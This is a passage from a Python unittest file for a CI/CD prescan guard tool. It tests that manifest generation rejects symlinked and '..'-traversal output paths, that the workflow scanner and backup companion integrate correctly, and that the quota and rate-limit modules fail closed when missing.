                prescan_guard.generate_rim(real_repo, rim_dir)

            # Relative output paths with symlinked ancestor directories and nonexistent-parent '..' traversal fail closed.
            prev_cwd = os.getcwd()
            try:
                os.chdir(real_repo)
                for bad_rel_symlink in (
                    Path("rim-linked-dir/out.json"),
                    Path("rim-link.json"),
                    Path("sub/../rim-linked-dir/out.json"),
                    Path("sub/../rim-link.json"),
                    Path("sub/../dangling.json"),
                ):
                    with self.assertRaisesRegex(ValueError, "symlink"):
                        prescan_guard.generate_rim(real_repo, bad_rel_symlink)
                for bad_rel_dir in (Path("rim-dir"), Path("sub/../rim-dir")):
                    with self.assertRaisesRegex(ValueError, "directory"):
                        prescan_guard.generate_rim(real_repo, bad_rel_dir)
                self.assertFalse((real_repo / "sub").exists())
            finally:
                os.chdir(prev_cwd)

            for bad_rim in (
                "rim-link.json",
                "rim-linked-dir/out.json",
                str(real_repo / "rim-linked-dir" / "out.json"),
                str(real_repo.resolve() / "rim-linked-dir" / "out.json"),
                "rim-dir",
            ):
                out_buf, err_buf = io.StringIO(), io.StringIO()
                with contextlib.redirect_stdout(out_buf), contextlib.redirect_stderr(err_buf):
                    rc = prescan_guard.main(["--repo", str(real_repo), "--generate-rim", bad_rim])
                self.assertEqual((rc, out_buf.getvalue()), (2, ""))
                self.assertIn("cicd-prescan-guard error:", err_buf.getvalue())
            self.assertEqual(outside.read_text(encoding="utf-8"), "untouched\n")
            self.assertFalse((Path(outside_td) / "out.json").exists())
            self.assertFalse((Path(outside_td) / "missing.json").exists())

    def test_workflow_scanner_and_backup_recovery_companion_seams(self) -> None:
        self.assertIs(prescan_guard.backup_recovery, backup_recovery)
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td) / "repo"
            wf_dir = repo / ".github" / "workflows"
            wf_dir.mkdir(parents=True)
            wf_text = "name: ci\non: push\n"
            (wf_dir / "ci.yml").write_text(wf_text, encoding="utf-8")
            self.assertEqual(
                prescan_guard.scan_github_workflows(repo),
                prescan_workflow_scanner.scan_workflow_text(".github/workflows/ci.yml", wf_text),
            )
            with mock.patch.object(prescan_guard, "prescan_workflow_scanner", None):
                with self.assertRaisesRegex(ValueError, "prescan_workflow_scanner"):
                    prescan_guard.scan_github_workflows(repo)

            # Backup recovery companion snapshots a generated RIM manifest and satisfies contract_schemas.
            rim_path = repo / prescan_guard.DEFAULT_RIM_MANIFEST
            prescan_guard.generate_rim(repo, rim_path)
            backup_dir = Path(td) / "backups"
            result = prescan_guard.backup_recovery.create_backup([rim_path], backup_dir, label="rim")
            self.assertEqual(contract_schemas.validate_backup_manifest(result["manifest"]), [])
            self.assertTrue(prescan_guard.backup_recovery.verify_backup(Path(result["snapshotDir"]))["ok"])

    def test_quota_and_rate_limiter_seams_fail_closed_when_module_missing(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td) / "repo"
            repo.mkdir()
            in_repo_cfg = repo / ".prescan-quotas.json"
            in_repo_cfg.write_text('{"maxFiles": 5}\n', encoding="utf-8")
            empty_cfg = repo / "empty-quotas.json"
            empty_cfg.write_text("{}\n", encoding="utf-8")
            ext_cfg = Path(td) / "ext-quotas.json"
            ext_cfg.write_text('{"maxFiles": 5}\n', encoding="utf-8")

            self.assertEqual(prescan_guard._load_quota_tracker(repo, None), (None, prescan_guard.DEFAULT_QUOTA_FILE))
            self.assertEqual(prescan_guard._load_quota_tracker(repo, empty_cfg), (None, prescan_guard.DEFAULT_QUOTA_FILE))
            tracker_in, report_in = prescan_guard._load_quota_tracker(repo, in_repo_cfg)
            self.assertIsInstance(tracker_in, rate_limit_guard.ScanQuotaTracker)
            self.assertEqual(report_in, ".prescan-quotas.json")
            tracker_ext, report_ext = prescan_guard._load_quota_tracker(repo, ext_cfg)
            self.assertIsInstance(tracker_ext, rate_limit_guard.ScanQuotaTracker)
            self.assertEqual(report_ext, "ext-quotas.json")

            policy = rate_limit_guard.RateLimitPolicy(max_requests=1, window_seconds=60.0)
            limiter = rate_limit_guard.SlidingWindowRateLimiter(policy)
            self.assertIsNone(prescan_guard._rate_limit_finding(repo, limiter, ".prescan-quotas.json"))
            denied = prescan_guard._rate_limit_finding(repo, limiter, ".prescan-quotas.json")
            self.assertIsNotNone(denied)
            self.assertEqual(denied["ruleId"], "NSA-RATE-01")  # type: ignore[index]

            with mock.patch.object(prescan_guard, "rate_limit_guard", None):
                with self.assertRaisesRegex(ValueError, "rate_limit_guard"):
                    prescan_guard._load_quota_tracker(repo, in_repo_cfg)
                with self.assertRaisesRegex(ValueError, "rate_limit_guard"):
                    prescan_guard._rate_limit_finding(repo, limiter, ".prescan-quotas.json")


if __name__ == "__main__":
    unittest.main()
